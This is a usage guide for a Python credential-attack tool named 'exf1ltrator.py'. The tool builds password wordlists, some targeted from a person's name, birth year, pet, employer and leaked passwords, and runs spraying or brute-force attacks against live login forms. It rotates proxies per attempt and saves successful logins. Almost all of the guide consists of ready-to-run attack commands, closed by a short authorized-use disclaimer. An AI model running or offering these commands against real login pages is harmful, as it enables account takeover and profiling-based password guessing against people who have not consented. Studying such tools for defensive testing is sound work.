# Usage Guide

## Requirements

- Python 3.8+
- `requests` (required for attack/hybrid modes)
- `beautifulsoup4` (optional, improves login form field detection)

```bash
pip install requests beautifulsoup4
```

## Modes

| Mode | Flag | What it does |
|---|---|---|
| Generate | `-m generate` | Builds a password wordlist and saves it to a file |
| Attack | `-m attack` | Tests an existing wordlist against a live login form |
| Hybrid | `-m hybrid` | Generates a wordlist, then immediately attacks with it |

---

## Mode 1: Generate

### General wordlist

Produces a ranked list of common human-pattern passwords (no personal targeting).

```bash
python exf1ltrator.py -m generate -c 3000 -o wordlist.txt
```

### Targeted wordlist

Builds candidates from specific personal details.

```bash
python exf1ltrator.py -m generate --targeted --name jordan --birthyear 1998 --pet rex -c 2000 -o targeted.txt
```

**Targeting flags (use any combination):**

| Flag | Description |
|---|---|
| `--name` | Target's name / username |
| `--birthyear` | Birth year |
| `--pet` | Pet name |
| `--company` | Company/employer name |
| `--old` | Comma-separated list of previously known/leaked passwords |

### Mutate an existing wordlist

Takes a wordlist you already have and applies common mutations (capitalization, leetspeak, digit/year suffixes) to expand it.

```bash
python exf1ltrator.py -m generate --mutate -P existing_list.txt -c 5000 -o mutated.txt
```

---

## Mode 2: Attack

Tests a wordlist against a live login form.

```bash
python exf1ltrator.py -m attack -u https://target.example/login -U usernames.txt -P wordlist.txt
```

**Required:**
- `-u` / `--url` — target login page
- `-P` / `--passwords` — path to a wordlist file

**Optional:**
- `-U` / `--usernames` — path to a usernames file (defaults to `admin` if omitted)
- `--spray` — try one password across all usernames before moving to the next password (default)
- `--brute` — try every password against each username before moving to the next user
- `-d` / `--delay` — base delay in seconds between attempts (default `1.5`)
- `--proxy` — path to a file of proxies (one per line), rotated per attempt
- `-dump` — save successful logins to `successful_logins.json`

**Single username without a file:**

```bash
echo student > user.txt
```

---

## Mode 3: Hybrid (generate + attack)

Generates a wordlist and attacks immediately, without a separate generate step.

```bash
python exf1ltrator.py -m hybrid -u https://target.example/login -U usernames.txt --targeted --name password -c 2000 -o generated.txt -d 2
```

- Same targeting flags as Mode 1 (`--targeted`, `--name`, `--birthyear`, `--pet`, `--company`, `--old`)
- Same attack flags as Mode 2 (`--spray`, `--brute`, `-d`, `--proxy`, `-dump`)
- **Note:** `-P` is ignored in hybrid mode — the wordlist is generated in-memory, not loaded from disk. The generated list is still saved to `-o` for reference.

---

## Reviewing Successful Logins

If you ran an attack with `-dump`, view saved results anytime with:

```bash
python exf1ltrator.py -dump /all
```

---

## Manual / Help

```bash
python exf1ltrator.py -man
```

Running the script with no arguments also shows this manual.

---

## Known Limitations

-tool isnt fully done, success isnt imminent, tool will be updated to be more intelligent.

---

## Authorized Use Only

This tool is intended strictly for authorized security testing, CTFs, and lab environments you own or have explicit permission to test. Unauthorized use against systems you do not own or have permission to test is illegal.
